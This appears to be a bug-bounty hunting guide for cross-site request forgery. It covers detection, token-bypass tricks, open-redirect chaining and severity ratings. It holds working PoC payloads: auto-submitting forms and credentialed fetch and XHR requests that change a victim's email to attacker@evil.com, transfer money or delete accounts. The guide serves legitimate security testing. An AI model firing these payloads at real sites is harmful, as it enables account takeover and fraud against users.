# Hunt: Cross-Site Request Forgery (CSRF)

## When CSRF Matters

CSRF is impactful when the action is state-changing and authenticated. High-value targets:

- Password / email change
- Account deletion
- Payment / transfer initiation
- Adding admin users
- Enabling/disabling 2FA
- API key generation
- OAuth app authorization
- Settings changes with security impact

## Detection

### Step 1: Identify State-Changing Requests
Intercept all POST, PUT, PATCH, DELETE requests in Burp. Filter by:
- No CSRF token
- CSRF token not validated (try removing or changing it)
- CSRF token in URL (can leak via Referer)

### Step 2: Check Protections

```
# Check for token
csrftoken=XXXXXXXX  (in body or header)
X-CSRF-Token: XXXXXXXX
X-XSRF-Token: XXXXXXXX

# Check for SameSite cookie attribute
Set-Cookie: session=abc; SameSite=Strict  → Protected against CSRF
Set-Cookie: session=abc; SameSite=Lax    → Protected for most cross-site, not for GET-based
Set-Cookie: session=abc                   → Vulnerable if no SameSite
```

### Step 3: Validation Bypass Attempts

```bash
# 1. Remove token entirely
# 2. Send empty token: csrftoken=
# 3. Send random value: csrftoken=aaaaaaa
# 4. Use another user's valid token (if not bound to session)
# 5. Change POST to GET: sometimes CSRF validation only on POST
```

## PoC Templates

### HTML Form (POST)
```html
<html>
<body onload="document.forms[0].submit()">
  <form action="https://target.com/settings/email" method="POST">
    <input type="hidden" name="email" value="attacker@evil.com" />
    <input type="hidden" name="confirm_email" value="attacker@evil.com" />
  </form>
</body>
</html>
```

### JSON POST (If No Content-Type Check)
```html
<html>
<body>
<script>
fetch('https://target.com/api/settings', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type': 'text/plain'},  // bypass preflight
  body: JSON.stringify({email: 'attacker@evil.com'})
});
</script>
</body>
</html>
```

### Multipart Form
```html
<html>
<body onload="document.forms[0].submit()">
  <form action="https://target.com/settings/avatar" method="POST" enctype="multipart/form-data">
    <input type="hidden" name="email" value="attacker@evil.com" />
  </form>
</body>
</html>
```

### GET-based CSRF (img tag)
```html
<img src="https://target.com/settings/delete-account?confirm=1" style="display:none">
```

### Auto-submitting via XMLHttpRequest
```html
<script>
var xhr = new XMLHttpRequest();
xhr.open("POST", "https://target.com/api/transfer", true);
xhr.withCredentials = true;
xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
xhr.send("amount=1000&to=attacker");
</script>
```

## Token Bypass Techniques

### Referer-Based Bypass
If protection is Referer-header only:
```html
<!-- Suppress Referer -->
<meta name="referrer" content="no-referrer">
<form ...>
```

Or host the PoC at: `https://target.com.attacker.com/csrf.html`
(Referer contains target.com so it passes substring checks)

### CSRF Token Not Tied to Session
```bash
# Log in as attacker, grab your CSRF token
# Use attacker's token in exploit targeting victim
# If accepted → not session-bound
```

### JSON CSRF with Content-Type Bypass
Some frameworks only check CSRF on `application/json`. Trick:
```javascript
// Use text/plain — no preflight — if server parses body regardless:
fetch(url, {
  method: 'POST',
  credentials: 'include',
  headers: { 'Content-Type': 'text/plain' },
  body: '{"action":"delete"}'
})
```

## CSRF + Open Redirect Chaining

If CSRF validation checks `Referer` header:
1. Find open redirect on `target.com`: `https://target.com/redirect?to=evil.com`
2. Host PoC at the open redirect destination
3. Referer shows `target.com` → passes check

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| CSRF → ATO (email/password change) | High-Critical |
| CSRF → Account deletion | High |
| CSRF → Payment / fund transfer | Critical |
| CSRF → Disable 2FA | High |
| CSRF → Admin privilege escalation | Critical |
| CSRF on low-impact action (preferences) | Low-Medium |
| CSRF on unauthenticated endpoint | Informational |
